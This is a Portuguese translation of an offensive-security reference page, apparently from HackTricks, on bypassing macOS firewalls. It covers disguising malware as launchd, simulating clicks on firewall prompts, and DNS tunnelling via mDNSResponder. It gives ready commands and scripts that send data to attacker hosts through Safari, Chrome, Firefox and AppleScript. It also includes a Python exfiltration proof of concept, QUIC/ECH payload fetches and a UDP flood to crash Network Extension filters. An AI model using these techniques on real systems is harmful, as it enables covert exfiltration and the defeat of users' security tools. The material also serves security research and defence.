# <span class="translation-source-anchor" id="macos-bypassing-firewalls"></span>Como contornar firewalls no macOS

{{#include ../../banners/hacktricks-training.md}}

## <span class="translation-source-anchor" id="found-techniques"></span>Técnicas encontradas

As seguintes técnicas funcionaram em alguns aplicativos de firewall para macOS.

### <span class="translation-source-anchor" id="abusing-whitelist-names"></span>Abusar de nomes na lista de permissões

- Por exemplo, chamar o malware usando nomes de processos conhecidos do macOS, como **`launchd`**

### <span class="translation-source-anchor" id="synthetic-click"></span>Clique simulado

- Se o firewall pedir permissão ao usuário, faça o malware **clicar em Permitir**

### <span class="translation-source-anchor" id="use-apple-signed-binaries"></span>**Usar binários assinados pela Apple**

- Como **`curl`**, mas também outros, como **`whois`**

### <span class="translation-source-anchor" id="well-known-apple-domains"></span>Domínios conhecidos da Apple

O firewall pode permitir conexões com domínios conhecidos da Apple, como **`apple.com`** ou **`icloud.com`**. E o iCloud pode ser usado como C2.

### <span class="translation-source-anchor" id="generic-bypass"></span>Contorno genérico

Algumas ideias para tentar contornar firewalls

### <span class="translation-source-anchor" id="check-allowed-traffic"></span>Verificar o tráfego permitido

Saber qual tráfego é permitido ajudará você a identificar domínios potencialmente incluídos na lista de permissões ou quais aplicativos têm permissão para acessá-los

```bash
lsof -i TCP -sTCP:ESTABLISHED
```

### <span class="translation-source-anchor" id="abusing-dns"></span>Abusar do DNS

No macOS, um processo **não** se comunica diretamente com o servidor DNS. A resolução de nomes é intermediada via **XPC** pelo **`mDNSResponder`** (`/usr/sbin/mDNSResponder`), um daemon do sistema assinado pela Apple. Assim, todas as consultas feitas na máquina deixam o host como tráfego **originado pelo `mDNSResponder`** , em vez de pelo processo que as solicitou. Por isso, os firewalls tendem a confiar incondicionalmente nesse daemon — bloqueá-lo interromperia a resolução de nomes em todo o sistema.<sup>[[1]](#references)</sup>

Isso faz do DNS um canal que permanece aberto mesmo quando o firewall bloqueia os próprios sockets do malware:<sup>[[1]](#references)</sup>

1. O malware tenta se conectar a `evil.com`. Sua conexão de saída **própria** é examinada pelo firewall e **bloqueada**.
2. Em vez disso, o malware pede ao `mDNSResponder` para **resolver** `evil.com` via XPC.
3. O firewall examina a consulta resultante, identifica o resolvedor confiável e assinado pela Apple como origem e **permite a conexão**.
4. A consulta chega ao servidor DNS — e, se o invasor executar o servidor autoritativo de `evil.com`, ele controla as duas pontas da comunicação.

Como o atacante controla essa zona, nunca é necessária uma «conexão»: os dados são exfiltrados dentro dos **rótulos consultados** (por exemplo, `<encoded-chunk>.evil.com`) e os comandos voltam dentro dos **registros de resposta** (TXT, A, CNAME…), o que constitui um túnel DNS clássico usando um processo totalmente autorizado.

Qualquer processo sem privilégios pode controlar o daemon diretamente, uma maneira fácil de confirmar que o caminho está aberto:

```bash
# resolution is performed by mDNSResponder on the caller's behalf
dns-sd -G v4v6 evil.com
```

### <span class="translation-source-anchor" id="via-browser-apps"></span>Por meio de aplicativos de navegador

- **oascript**

```applescript
tell application "Safari"
    run
    tell application "Finder" to set visible of process "Safari" to false
    make new document
    set the URL of document 1 to "https://attacker.com?data=data%20to%20exfil
end tell
```

- Google Chrome

```bash
"Google Chrome" --crash-dumps-dir=/tmp --headless "https://attacker.com?data=data%20to%20exfil"
```

- Firefox

```bash
firefox-bin --headless "https://attacker.com?data=data%20to%20exfil"
```

- Safari

```bash
open -j -a Safari "https://attacker.com?data=data%20to%20exfil"
```

### <span class="translation-source-anchor" id="via-processes-injections"></span>Por meio de injeções em processos

Se você puder **injetar código em um processo** que tenha permissão para se conectar a qualquer servidor, poderá contornar as proteções do firewall:


{{#ref}}
macos-proces-abuse/
{{#endref}}

---

## <span class="translation-source-anchor" id="recent-macos-firewall-bypass-vulnerabilities-2023-2025"></span>Vulnerabilidades recentes de desvio do firewall do macOS (2023–2025)

### <span class="translation-source-anchor" id="web-content-filter-screen-time-bypass--cve-2024-44206"></span>Desvio do filtro de conteúdo da Web (Tempo de Uso) – **CVE-2024-44206**
Em julho de 2024, a Apple corrigiu um bug crítico no Safari/WebKit que comprometia o “Filtro de conteúdo da Web” usado em todo o sistema pelos controles parentais do Tempo de Uso.
Um URI especialmente criado (por exemplo, com “://” codificado duas vezes na URL) não é reconhecido pela ACL do Tempo de Uso, mas é aceito pelo WebKit, então a solicitação é enviada sem filtragem. Assim, qualquer processo capaz de abrir um URL (inclusive código em sandbox ou não assinado) pode acessar domínios explicitamente bloqueados pelo usuário ou por um perfil de MDM.<sup>[[2]](#references)</sup>

Teste prático (sistema sem correção):

```bash
open "http://attacker%2Ecom%2F./"   # should be blocked by Screen Time
# if the patch is missing Safari will happily load the page
```

### <span class="translation-source-anchor" id="packet-filter-pf-rule-ordering-bug-in-early-macos-14-sonoma"></span>Bug de ordenação de regras do Packet Filter (PF) nas primeiras versões do macOS 14 “Sonoma”
Durante o ciclo beta do macOS 14, a Apple introduziu uma regressão no wrapper de espaço de usuário em torno de **`pfctl`**.
As regras adicionadas com a palavra-chave `quick` (usada por muitos mecanismos de interrupção de VPN) eram silenciosamente ignoradas, causando vazamentos de tráfego mesmo quando a interface gráfica de uma VPN/firewall indicava *bloqueado*. O bug foi confirmado por vários fornecedores de VPN e corrigido na RC 2 (compilação 23A344).<sup>[[6]](#references)</sup>

Verificação rápida de vazamentos:

```bash
pfctl -sr | grep quick       # rules are present…
sudo tcpdump -n -i en0 not port 53   # …but packets still leave the interface
```

### <span class="translation-source-anchor" id="abusing-apple-signed-helper-services-legacy--pre-macos-112"></span>Abuso de serviços auxiliares assinados pela Apple (legado – anterior ao macOS 11.2)
Antes do macOS 11.2, a **`ContentFilterExclusionList`** permitia que cerca de 50 binários da Apple, como **`nsurlsessiond`** e a App Store, contornassem todos os firewalls de filtro de soquete implementados com o framework Network Extension (LuLu, Little Snitch etc.).
O malware podia simplesmente iniciar um processo excluído — ou injetar código nele — e tunelar seu próprio tráfego pelo soquete já autorizado. A Apple removeu completamente a lista de exclusão no macOS 11.2, mas a técnica ainda é relevante em sistemas que não podem ser atualizados.<sup>[[3]](#references)</sup>

Exemplo de prova de conceito (anterior à versão 11.2):

```python
import subprocess, socket
# Launch excluded App Store helper (path collapsed for clarity)
subprocess.Popen(['/System/Applications/App\\ Store.app/Contents/MacOS/App Store'])
# Connect through the inherited socket
s = socket.create_connection(("evil.server", 443))
s.send(b"exfil...")
```

### <span class="translation-source-anchor" id="quicech-to-evade-network-extension-domain-filters-macos-12"></span>QUIC/ECH para contornar filtros de domínio do Network Extension (macOS 12+)
Os NEFilter Packet/Data Providers identificam o SNI/ALPN do TLS ClientHello. Com **HTTP/3 sobre QUIC (UDP/443)** e **Encrypted Client Hello (ECH)** , o SNI permanece criptografado, o NetExt não consegue analisar o fluxo e as regras de nome de host frequentemente falham em modo aberto, permitindo que o malware acesse domínios bloqueados sem recorrer ao DNS.<sup>[[5]](#references)</sup>

PoC mínimo:

```bash
# Chrome/Edge – force HTTP/3 and ECH
/Applications/Google\ Chrome.app/Contents/MacOS/Google\ Chrome \
  --enable-quic --origin-to-force-quic-on=attacker.com:443 \
  --enable-features=EncryptedClientHello --user-data-dir=/tmp/h3test \
  https://attacker.com/payload

# cURL 8.10+ built with quiche
curl --http3-only https://attacker.com/payload
```

Se QUIC/ECH ainda estiver habilitado, esta é uma maneira fácil de contornar filtros de nome de host.

### <span class="translation-source-anchor" id="macos-15-sequoia-network-extension-instability-20242025"></span>Instabilidade do Network Extension no macOS 15 “Sequoia” (2024–2025)
As primeiras versões 15.0/15.1 travam filtros de **Network Extension** de terceiros (LuLu, Little Snitch, Defender, SentinelOne etc.). Quando o filtro reinicia, o macOS descarta suas regras de fluxo e muitos produtos falham em modo aberto. Inundar o filtro com milhares de fluxos UDP curtos (ou forçar QUIC/ECH) pode provocar repetidamente a falha e abrir uma janela para C2/exfiltração, enquanto a interface gráfica ainda informa que o firewall está em execução.<sup>[[4]](#references)</sup>

Reprodução rápida (ambiente de laboratório seguro):

```bash
# create many short UDP flows to exhaust NE filter queues
python3 - <<'PY'
import socket, os
for i in range(5000):
    s = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
    s.sendto(b'X'*32, ('1.1.1.1', 53))
PY
# watch for NetExt crash / reconnect loop
log stream --predicate 'subsystem == "com.apple.networkextension"' --style syslog
```

---

## <span class="translation-source-anchor" id="tooling-tips-for-modern-macos"></span>Dicas de ferramentas para o macOS moderno

1. Inspecione as regras PF atuais geradas pelos firewalls com interface gráfica:
   ```bash
   sudo pfctl -a com.apple/250.ApplicationFirewall -sr
   ```
2. Enumere os binários que já têm o entitlement *outgoing-network* (útil para aproveitar permissões existentes):
   ```bash
   codesign -d --entitlements :- /path/to/bin 2>/dev/null \
       | plutil -extract com.apple.security.network.client xml1 -o - -
   ```
3. Registre programaticamente seu próprio filtro de conteúdo do Network Extension em Objective-C/Swift.  
   Um PoC mínimo sem necessidade de root, que encaminha pacotes para um socket local, está disponível no código-fonte do **LuLu** , de Patrick Wardle.

## <span class="translation-source-anchor" id="references"></span>Referências

- [1] [DEF CON 26 - Patrick Wardle - Fire & Ice: criando e quebrando firewalls do macOS](https://www.youtube.com/watch?v=UlT5KFTMn2k)
- [2] [Contorno do filtro de conteúdo da Web da Apple permite acesso irrestrito a conteúdo bloqueado (CVE-2024-44206) - Nosebeard Labs](https://nosebeard.co/advisories/nbl-001.html)
- [3] [Apple remove recurso do macOS que permitia que apps contornassem a segurança do firewall - The Hacker News](https://thehackernews.com/2021/01/apple-removes-macos-feature-that.html)
- [4] [Produtos de cibersegurança deixam de funcionar após atualização para macOS Sequoia - SecurityWeek](https://www.securityweek.com/cybersecurity-products-conking-out-after-macos-sequoia-update/)
- [5] [Use a proteção de rede para ajudar a impedir conexões do macOS com sites maliciosos - Microsoft Defender for Endpoint | Microsoft Learn](https://learn.microsoft.com/en-us/defender-endpoint/network-protection-macos)
- [6] [Bug no firewall do macOS 14 Sonoma corrigido! - Blog da Mullvad VPN](https://mullvad.net/en/blog/2023/9/22/macos-14-sonoma-firewall-bug-fixed)

{{#include ../../banners/hacktricks-training.md}}
